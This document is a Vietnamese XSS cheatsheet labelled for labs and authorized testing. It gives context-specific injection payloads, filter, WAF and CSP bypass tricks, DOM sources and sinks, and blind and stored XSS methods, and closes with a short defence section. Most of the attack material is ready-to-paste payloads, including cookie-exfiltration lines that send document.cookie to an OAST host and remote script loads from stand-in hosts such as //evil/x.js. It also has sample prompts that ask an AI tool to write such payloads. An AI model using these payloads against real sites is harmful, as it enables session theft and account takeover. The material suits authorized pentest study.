# 23 — Cheatsheet XSS (lab / được cấp phép)

## 1. Xác định context trước khi chèn payload

| Context | Ví dụ điểm chèn | Payload thử nhanh |
|---|---|---|
| HTML body | `<p>SEARCH</p>` | `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>` |
| Attribute (double/single quote) | `<input value="SEARCH">` | `" onmouseover="alert(1)` hoặc `' onfocus='alert(1)' autofocus='` |
| Attribute không quote | `<div class=SEARCH>` | `x onmouseover=alert(1)` |
| Trong `<script>` (string) | `var x = "SEARCH";` | `";alert(1);//`, `';alert(1);//`, `</script><script>alert(1)</script>` |
| Trong JS (không quote) | `var x = SEARCH;` | `alert(1)` hoặc `[1].map(alert)` |
| URL/href | `<a href="SEARCH">` | `javascript:alert(1)` (một số browser cần encode/`\t`/`\n`) |
| Style | `style="background:url(SEARCH)"` | `url(javascript:alert(1))` (khó), CSS injection |
| Markdown / rich text | render thô | `<img src=x onerror=alert(1)>`, `[x](javascript:alert(1))` |

- Lưu ý: `javascript:` chỉ chạy trong ngữ cảnh href/src; nhiều browser chặn khi click từ thẻ mới — kiểm tra thực tế.

- Thử **3 probe duy nhất** cho mỗi context: `<b>X</b>`, `"`, `'` — xem ký tự nào bị encode/mất, từ đó chọn payload.
- Ghi lại reflection: raw, HTML-encoded, URL-encoded, JSON-escaped, stripped.

## 2. Payload cơ bản theo context

```html
<!-- HTML body -->
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">

<!-- attribute -->
" autofocus onfocus=alert(1) x="
' onclick='alert(1)'
" onmouseover="alert(1)

<!-- trong <script> string -->
";alert(1)//
';alert(1)//
</script><script>alert(1)</script>

<!-- không cần <> khi filter chặn -->
<img src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<select><option onmouseover=alert(1)>

<!-- exfil cookie (lab, HttpOnly không đọc được) -->
<script>fetch('https://oast.example/?c='+encodeURIComponent(document.cookie))</script>
<img src=x onerror="this.src='https://oast.example/?c='+btoa(document.domain)">
```

- Ghi chú: `<script>` chèn qua innerHTML **không chạy** — dùng `<img onerror>`, `<svg onload>`, `<iframe srcdoc>`.
- Khi chặn `alert` (CSP/override): dùng `prompt(1)`, `console.log`, `print()`, hoặc gửi callback tới OAST/Collaborator.

## 3. Filter / WAF bypass — các mẹo hay dùng

| Filter chặn | Cách thử |
|---|---|
| `script` (chuỗi) | `<scr<script>ipt>alert(1)</script>` (nếu replace không đệ quy), `<img onerror>`, `<svg onload>` |
| `on\w+=` | `<svg/onload=alert(1)>`, `%0aonload=`, sự kiện khác (`ontoggle`, `onanimationstart`) |
| `<` `>` | encoding URL `%3C%3E`, `\u003c` (nếu echo vào JS), dùng `javascript:` trong href |
| quote bị encode | tìm context không quote; dùng `String.fromCharCode` trong script string |
| `alert` | `confirm(1)`, `[]['filter']['constructor']('alert(1)')()` |
| `document.cookie` | `fetch` tới OAST, `window.location='//oast/?a='+document.domain` |
| CSP `script-src 'self'` | tìm JSONP endpoint cùng origin, upload file JS, Angular/React (không nguy hiểm nếu default escape), DOM sink |
| CSP không `object-src` | `<object data=...>` (cũ), base-uri `'self'` → `<base href=//evil/>` |
| CSP `'unsafe-inline'` | payload inline bình thường; `<script src=//evil/x.js>` chỉ khi `script-src` cho phép |
| Angular | `{{constructor.constructor('alert(1)')()}}` (AngularJS chưa sandbox bootstrapping) |
| React | `dangerouslySetInnerHTML` / `href="javascript:..."` (React cũ) — kiểm DOM sink |

- Kiểm tra CSP trước: `curl -sI https://target | grep -i content-security-policy` hoặc dùng `web-probe` (finding `weak_csp`).
- Nếu CSP có `nonce`/`hash`: tìm dangling markup, base-uri thiếu, `strict-dynamic` bypass qua script được phép (vd Google Analytics/JSONP).

## 4. DOM XSS — sources & sinks

- **Sources:** `location.hash/search/href`, `document.URL`, `document.referrer`, `window.name`, `postMessage`, `localStorage`, `document.cookie` (nếu đọc được).
- **Sinks nguy hiểm:** `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, `setInterval(string)`, `Function`, `element.src`/`href` với `javascript:`, `jQuery $()`/`.html()`.
- **jQuery selector:** `$(location.hash)` → `https://target/#<img src=x onerror=alert(1)>` (jQuery < 3.5).
- Kiểm tra tay: dừng ở breakpoint / DevTools `Sources → Event Listener` hoặc fuzz `#` với `"?x=", '<b>'` và xem được render vào DOM.
- **postMessage:** `window.addEventListener('message', e => { ... })` không kiểm `e.origin` + đưa vào sink → test từ iframe evil.

## 5. Blind XSS & stored

- Nhập payload gửi callback OAST/Collaborator vào các field sẽ được admin xem: profile, support ticket, comment, User-Agent (`<script src=//oast/b.js>`), header `X-Forwarded-For`.
- Gói blind payload ngắn gọn: `javascript:'\"'><script src=//oast.example/b.js></script>` hoặc `<img src=//oast.example/?c=...>`; xem `events` trên OAST sau vài giờ.
- Stored XSS: kiểm tra cả biến thể render qua markdown/HTML sanitizer (vd purify bypass cũ), avatar SVG, file upload `.html`/`.svg`.

## 6. Tools & labs

- **Tools:** Burp Repeater/Intruder + DOM Invader, browser DevTools, `dalfox` (`dalfox url ... --blind https://oast`), `XSStrike`, `kxss`, `xsstrike`, `gau`/`paramspider` (tìm param), Collaborator/OAST (`interactsh`).
- **Labs:** PortSwigger XSS labs (reflected, stored, DOM, CSP, Angular), OWASP Juice Shop, DVWA, prompt(1) club.

## 7. Phòng thủ

1. **Context-aware output encoding** theo từng context (HTML, attribute, JS, URL, CSS) — dùng encoder của framework, không tự viết regex replace.
2. **Framework auto-escape** (React/Vue/Angular); cấm `dangerouslySetInnerHTML`, `v-html`, `innerHTML` với input người dùng; nếu cần rich text → sanitizer thư viện cập nhật (DOMPurify mới).
3. **CSP mạnh**: `default-src 'none'; script-src 'self' 'nonce-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`, bật `require-trusted-types-for 'script'` khi được.
4. **Cookie**: `HttpOnly`, `Secure`, `SameSite=Lax/Strict` — giảm hậu quả khi có XSS.
5. **Trusted Types / Sanitizer API** cho DOM sink; không dùng `eval`/`new Function`, tránh `setTimeout(string)`.
6. **postMessage**: kiểm `origin` chính xác, không gửi dữ liệu nhạy cảm; `targetOrigin` cụ thể khi post.
7. **Upload**: buộc content-type an toàn (`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`), không serve HTML từ user upload.
8. Giám sát: log CSP report-uri/endpoint, WAF chặn `<script`, phát hiện payload OAST trong log.

## 8. Prompt mẫu cho GAUGE

```
Mình có điểm chèn ngay trong thẻ <input value="?q=..."> và server chỉ encode dấu nháy
đơn, không encode dấu nháy kép. Viết 3 payload XSS ngắn khai thác context này, kèm
1 payload gửi callback tới OAST (https://oast.lab.example) và giải thích 1 dòng mỗi cái.
```

```
CSP của lab: script-src 'self' https://cdn.example; object-src 'none'. Tìm hướng
bypass không dùng inline script, dựa vào endpoint JSONP/upload cùng origin — checklist 5 bước.
```
